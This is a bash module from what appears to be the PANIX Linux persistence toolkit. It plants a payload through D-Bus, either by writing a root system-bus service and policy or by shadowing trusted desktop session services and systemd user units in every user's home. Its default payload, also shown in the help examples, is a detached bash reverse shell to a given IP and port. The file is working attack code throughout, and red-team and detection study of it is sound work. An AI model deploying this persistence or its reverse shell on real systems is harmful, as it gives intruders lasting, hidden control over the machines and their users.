setup_dbus() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local mechanism=""

	# Check that D-Bus is installed by ensuring a key command exists.
	if ! command -v dbus-daemon &>/dev/null; then
		echo "Error: D-Bus does not appear to be installed or not in PATH."
		exit 1
	fi

	usage_dbus() {
		echo "Usage: ./panix.sh --dbus [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --system                           System bus persistence (root only, requires manual trigger)"
		echo "  --session                          Session bus persistence (no root needed, auto-executes on login)"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --system                           System bus persistence (root only, requires manual trigger)"
		echo "  --session                          Session bus persistence (no root needed, auto-executes on login)"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--system | --session )
				mechanism="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default (system bus, root only):"
				echo "sudo ./panix.sh --dbus --default --ip 10.10.10.10 --port 1337 --system"
				echo ""
				echo "--default (session bus, no root needed):"
				echo "./panix.sh --dbus --default --ip 10.10.10.10 --port 1337 --session"
				echo ""
				echo "--custom (system bus):"
				echo "sudo ./panix.sh --dbus --custom --payload 'bash -i >& /dev/tcp/10.10.10.10/1337 0>&1' --system"
				echo ""
				echo "--custom (session bus):"
				echo "./panix.sh --dbus --custom --payload 'nohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" > /dev/null 2>&1 &' --session"
				exit 0
				;;
			--help|-h )
				usage_dbus
				exit 0
				;;
			* )
				echo "Invalid option for --dbus: $1"
				echo "Try './panix.sh --dbus --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Validate that exactly one of --default or --custom is provided.
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --dbus --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --dbus --help' for more information."
		exit 1
	fi

	# Default mechanism: --system when root, require explicit choice otherwise
	if [[ -z $mechanism ]]; then
		if check_root; then
			mechanism="--system"
			echo "[*] No mechanism specified; defaulting to --system (root detected)."
		else
			echo "Error: --system or --session must be specified."
			echo "Try './panix.sh --dbus --help' for more information."
			exit 1
		fi
	fi

	# For --default, require --ip and --port.
	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --dbus --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	# For --custom, require --payload.
	if [[ $custom -eq 1 ]]; then
		if [[ -z $payload ]]; then
			echo "Error: --payload must be specified when using --custom."
			echo "Try './panix.sh --dbus --help' for more information."
			exit 1
		fi
	fi

	case $mechanism in
		--system )
			# ============================================================
			# System bus persistence (original technique, root only)
			# ============================================================
			if ! check_root; then
				echo "Error: --system requires root privileges."
				exit 1
			fi

			### 1. Create/Update the D-Bus service file.
			local service_file="/usr/share/dbus-1/system-services/org.panix.persistence.service"
			if [[ ! -d $(dirname "$service_file") ]]; then
				echo "Error: $(dirname "$service_file") does not exist. D-Bus may not be installed/configured."
				exit 1
			fi

			cat <<'EOF' > "$service_file"
[D-BUS Service]
Name=org.panix.persistence
Exec=/usr/local/bin/dbus-panix.sh
User=root
EOF
			echo "[+] Created/updated D-Bus service file: $service_file"

			### 2. Create/Update the payload script.
			local payload_script="/usr/local/bin/dbus-panix.sh"
			cat <<EOF > "$payload_script"
#!/bin/bash
# When D-Bus triggers this service, execute payload.
${payload}
EOF
			chmod +x "$payload_script"
			echo "[+] Created/updated payload script: $payload_script"

			### 3. Create/Update the D-Bus configuration file.
			local conf_file="/etc/dbus-1/system.d/org.panix.persistence.conf"
			if [[ ! -d $(dirname "$conf_file") ]]; then
				echo "Error: $(dirname "$conf_file") does not exist. D-Bus may not be installed/configured."
				exit 1
			fi

			cat <<'EOF' > "$conf_file"
<!DOCTYPE busconfig PUBLIC "-//freedesktop//DTD D-Bus Bus Configuration 1.0//EN"
	"http://www.freedesktop.org/standards/dbus/1.0/busconfig.dtd">
<busconfig>
	<!-- Allow any user to own, send to, and access the specified service -->
	<policy context="default">
		<allow own="org.panix.persistence"/>
		<allow send_destination="org.panix.persistence"/>
		<allow send_interface="org.panix.persistence"/>
	</policy>
</busconfig>
EOF
			echo "[+] Created/updated D-Bus config file: $conf_file"

			### Final step: Restart D-Bus to apply changes.
			echo "[*] Restarting D-Bus..."
			systemctl restart dbus
			if [[ $? -eq 0 ]]; then
				echo "[+] D-Bus restarted successfully."
			else
				echo "[-] Failed to restart D-Bus. You may need to restart it manually."
			fi

			echo "[+] D-Bus system bus persistence module completed. Test with:"
			echo "    dbus-send --system --type=method_call --dest=org.panix.persistence /org/panix/persistence org.panix.persistence.Method"
			;;

		--session )
			# ============================================================
			# Session bus persistence (user-land, no root required)
			# Reference: https://grahamhelton.com/blog/D-Bus-Drifting
			# Hijacks the D-Bus session bus service search path to shadow
			# a legitimate auto-activated service. The malicious service
			# file is placed in ~/.local/share/dbus-1/services/ which has
			# higher priority than /usr/share/dbus-1/services/.
			# The payload auto-executes on the next user login when the
			# desktop environment requests the shadowed service.
			#
			# If the target service has SystemdService= in its .service
			# file, we also shadow the systemd user unit so that systemd
			# starts our wrapper instead of the original binary.
			# ============================================================

			# Find a suitable D-Bus session service to shadow.
			# We look for commonly auto-activated services that start on login.
			local target_service=""
			local target_service_file=""
			local original_exec=""
			local systemd_unit_name=""

			local service_search_dirs=(
				"/usr/share/dbus-1/services"
				"/usr/local/share/dbus-1/services"
			)

			# Candidate services ordered by likelihood of auto-activation on login.
			# We prefer pure D-Bus-activated services (no SystemdService=) first.
			local candidate_services=(
				"ca.desrt.dconf"
				"org.a11y.Bus"
				"org.freedesktop.Notifications"
				"org.freedesktop.FileManager1"
				"org.freedesktop.portal.Desktop"
				"org.freedesktop.secrets"
				"org.gnome.ScreenSaver"
				"org.gnome.Shell.CalendarServer"
				"org.kde.StatusNotifierWatcher"
				"org.xfce.Panel"
			)

			# Pass 1: prefer services WITHOUT SystemdService= (pure D-Bus activation)
			for candidate in "${candidate_services[@]}"; do
				for search_dir in "${service_search_dirs[@]}"; do
					local svc_file="${search_dir}/${candidate}.service"
					if [[ -f "$svc_file" ]]; then
						if ! grep -q "^SystemdService=" "$svc_file" 2>/dev/null; then
							target_service="$candidate"
							target_service_file="$svc_file"
							original_exec=$(grep "^Exec=" "$svc_file" | head -1 | cut -d= -f2-)
							break 2
						fi
					fi
				done
			done

			# Pass 2: if no pure D-Bus service found, use one with SystemdService=
			# (we will also shadow the systemd user unit)
			if [[ -z "$target_service" ]]; then
				for candidate in "${candidate_services[@]}"; do
					for search_dir in "${service_search_dirs[@]}"; do
						local svc_file="${search_dir}/${candidate}.service"
						if [[ -f "$svc_file" ]]; then
							target_service="$candidate"
							target_service_file="$svc_file"
							original_exec=$(grep "^Exec=" "$svc_file" | head -1 | cut -d= -f2-)
							systemd_unit_name=$(grep "^SystemdService=" "$svc_file" 2>/dev/null | head -1 | cut -d= -f2-)
							break 2
						fi
					done
				done
			fi

			if [[ -z "$target_service" ]]; then
				echo "Error: Could not find a suitable D-Bus session service to shadow."
				echo "Ensure a desktop environment is installed (GNOME, KDE, XFCE, etc.)."
				echo "Checked candidates: ${candidate_services[*]}"
				exit 1
			fi

			echo "[*] Shadowing D-Bus session service: $target_service"
			echo "[*] Original service file: $target_service_file"
			echo "[*] Original Exec: $original_exec"
			if [[ -n "$systemd_unit_name" ]]; then
				echo "[*] Service is systemd-managed (${systemd_unit_name}); will also shadow the systemd user unit."
			fi

			# Deploy session bus persistence for a single user
			deploy_session_dbus() {
				local home_dir="$1"
				local user_services_dir="${home_dir}/.local/share/dbus-1/services"
				local wrapper_script="${home_dir}/.local/share/dbus-panix-session.sh"
				local shadow_service="${user_services_dir}/${target_service}.service"

				# Create services directory
				mkdir -p "$user_services_dir"

				# Create wrapper script that runs payload then execs whatever
				# arguments are passed. This makes the wrapper generic: D-Bus
				# passes the original binary, and so does the systemd unit.
				printf '#!/bin/bash\n# PANIX\n%s\nexec "$@"\n' "$payload" > "$wrapper_script"
				chmod +x "$wrapper_script"
				echo "[+] Created wrapper script: $wrapper_script"

				# Create the shadowing D-Bus service file.
				# D-Bus finds this before the system copy because
				# ~/.local/share/dbus-1/services/ has higher search priority.
				# The original binary is passed as an argument to the wrapper.
				printf '[D-BUS Service]\n# PANIX\nName=%s\nExec=%s %s\n' "$target_service" "$wrapper_script" "$original_exec" > "$shadow_service"
				echo "[+] Created shadow D-Bus service: $shadow_service"

				# If the target service is managed by systemd, also create a
				# shadow systemd user unit. ~/.config/systemd/user/ overrides
				# /usr/lib/systemd/user/, so systemd runs our wrapper instead
				# of the original binary on login.
				if [[ -n "$systemd_unit_name" ]]; then
					local user_systemd_dir="${home_dir}/.config/systemd/user"
					local shadow_unit="${user_systemd_dir}/${systemd_unit_name}"

					mkdir -p "$user_systemd_dir"

					# Find the original systemd unit to copy and modify
					local orig_unit=""
					for unit_dir in /usr/lib/systemd/user /etc/systemd/user /usr/local/lib/systemd/user; do
						if [[ -f "${unit_dir}/${systemd_unit_name}" ]]; then
							orig_unit="${unit_dir}/${systemd_unit_name}"
							break
						fi
					done

					if [[ -n "$orig_unit" ]]; then
						# Copy the original unit and replace ExecStart with our wrapper
						local orig_exec_start
						orig_exec_start=$(grep "^ExecStart=" "$orig_unit" | head -1 | cut -d= -f2-)

						# Add PANIX marker and replace ExecStart
						{
							echo "# PANIX"
							sed "s|^ExecStart=.*|ExecStart=${wrapper_script} ${orig_exec_start}|" "$orig_unit"
						} > "$shadow_unit"

						echo "[+] Created shadow systemd unit: $shadow_unit"
					else
						# No original unit found; create a minimal one
						printf '# PANIX\n[Unit]\nDescription=PANIX D-Bus session wrapper\n\n[Service]\nType=dbus\nBusName=%s\nExecStart=%s %s\n' \
							"$target_service" "$wrapper_script" "$original_exec" > "$shadow_unit"

						echo "[+] Created minimal shadow systemd unit: $shadow_unit"
					fi
				fi

				# Fix ownership when running as root for non-root users
				if check_root; then
					local owner
					owner=$(stat -c '%U:%G' "$home_dir" 2>/dev/null)
					if [[ -n "$owner" ]]; then
						chown "$owner" "$wrapper_script"
						chown -R "$owner" "${home_dir}/.local/share/dbus-1"
						if [[ -n "$systemd_unit_name" ]]; then
							chown -R "$owner" "${home_dir}/.config/systemd"
						fi
					fi
				fi
			}

			if check_root; then
				# As root, deploy for all non-system users
				for user_home in /home/*; do
					if [[ -d "$user_home" ]]; then
						deploy_session_dbus "$user_home"
					fi
				done
			else
				deploy_session_dbus "$HOME"
			fi

			echo "[+] D-Bus session bus persistence established!"
			echo "[*] Persistence triggers automatically on the next user login."
			echo "[*] The shadowed service ($target_service) will activate the payload"
			echo "    when the desktop environment requests it."
			;;
	esac
}
